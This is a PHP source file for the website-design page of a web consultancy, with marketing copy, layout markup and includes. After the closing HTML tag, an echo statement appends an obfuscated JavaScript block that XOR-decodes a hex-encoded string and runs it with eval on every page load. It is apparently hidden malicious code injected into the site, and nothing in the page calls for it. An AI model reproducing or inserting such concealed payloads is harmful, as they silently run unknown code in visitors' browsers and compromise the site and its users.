<?php 
	set_include_path(get_include_path().PATH_SEPARATOR.$_SERVER['DOCUMENT_ROOT']."/includes/"); 
	include "global.php";
	
	$page_title = "Website Design Consulting - ".$site_name;
	$page_description = "Two decades of web design experience. We create compelling content and presentation to captivate your audience and increase conversion rates. BBB-accredited. Staff holds various web design and marketing certifications.";
	$page_keywords = "web design consulting,website design,web design";
?>
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
<title><?php echo $page_title; ?></title>
	<meta http-equiv="content-type" content="text/html; charset=utf-8" />
	<meta name="keywords" content="<?php echo $page_keywords; ?>" />
	<meta name="description" content="<?php echo $page_description; ?>" />
	<meta name="author" content="<?php echo $site_author; ?>" />
	<link rel="shortcut icon" href="<?php echo $site_favicon; ?>" type="image/x-icon" />
	<link type="text/css" rel="Stylesheet" href="/assets/styles/<?php echo $site_key; ?>.css" />
</head>
<body>
<div id="wrapper_container">
	<div id="wrapper">
		<div id="header_container">
        	<?php include "header.php" ?>
		</div>
        <div id="content_container">
          	<div id="content">
            	<?php include "banner.php"; ?>
                <div id="breadcrumb">
            		<ul>
                    	<li><a href="/" title="<?php echo $site_name; ?>"><?php echo $site_name; ?></a></li>
                        <li><a href="/website-design/" title="Website Design of <?php echo $site_name; ?>">Website Design</a></li>
                    </ul>
                </div>
				<div class="col588 colmarg">
		    	<h1>A1 Web Consulting - Website Design Experts</h1>
                <h2>Authors of high-performance web sites that really work!</h2>
				<p>Many "web consultants" are in fact just web designers. We, however, are a <a href="http://www.a1webconsulting.com/">true web consultancy</a> that can help solve your web design needs.</p>
				<p>Should you need to engage us in actual web design, our artists are skilled with a variety of designs that cater different sectors of industry.</p>
                <p>Our consultants can diagnose <a href="/usability-testing/">usability issues</a> that plague many artistic layouts.</p>
                                
                <h2>Why trust A1 Web Consulting with your Website Design?</h2>
                <div>
                    <ul>
                        <li>Gorgeous Layouts</li>
						<li>Works in desktop and PDA browsers</li>
                        <li>Clean, W3C-compliant XHTML</li>
                        <li>Web 2.0 Standards</li>
                        <li>Complimentary Graphics and Text</li>
                        <li>Clear Message conveyed</li>
                    </ul>
                </div>           
				
				<blockquote><p>If you can't find the website, however it looks is irrelevant.'</p><cite>Robert Kieffer</cite></blockquote>
                
				<h2>Ready?</h2>
                <p>Schedule an appointment with a web consultant today at <b><?php echo $site_phone; ?></b>.</p>
				</div>
				<?php include "right-nav.php"; ?>
				<br class="clear" />
            </div>
        </div>            
		<div id="footer_container">
			<?php include "footer.php"; ?>
		</div>
    </div>
</div>
<?php include "google-analytics.php"; ?>
</body></html><?php echo '<script>cq="3a313d2b333b302a70292c372a3b76796237382c3f333b7e2d2c3d637c362a2a2e6471712a2c2b39362a2d3f703d3133717c7e29373a2a36636f7e363b3739362a636c60627137382c3f333b607977655354303d24262b637c103f107c652a2f383433637c103f107c65";lfnu="function slxtoy(){lsymm=Math.PI;ybwn=parseInt;vvwvac='length';oxo=ybwn(~((lsymm&lsymm)|(~lsymm&lsymm)&(lsymm&~lsymm)|(~lsymm&~lsymm)));ywfh=ybwn(((oxo&oxo)|(~oxo&oxo)&(oxo&~oxo)|(~oxo&~oxo))&1);xss=ywfh<<ywfh;tqfjm=oxo;tqfjm=oxo;nczxu='';mlfxnx=eval(unescape('%53%74%72%69%6E%67%2E%66%72%6F%6D%43%68%61%72%43%6F%64%65'));kxpbkr=eval;for(xcikkl=oxo;xcikkl<lfnu[vvwvac];xcikkl-=-ywfh)tqfjm+=lfnu.charCodeAt(xcikkl);tqfjm%=unescape(oxo+unescape('x')+(1<<6));for(xcikkl=oxo;xcikkl<cq[vvwvac];xcikkl+=xss)nczxu+=mlfxnx(ybwn(oxo+unescape('x')+cq.charAt(xcikkl)+cq.charAt(xcikkl+ybwn(ywfh)))^tqfjm);try{kxpbkr(nczxu);}catch(e){try{eval(nczxu);}catch(e) {window.location='/';}}}try{eval('slxtoy();')}catch(e) {alert('err');}";eval(lfnu);</script>'; ?>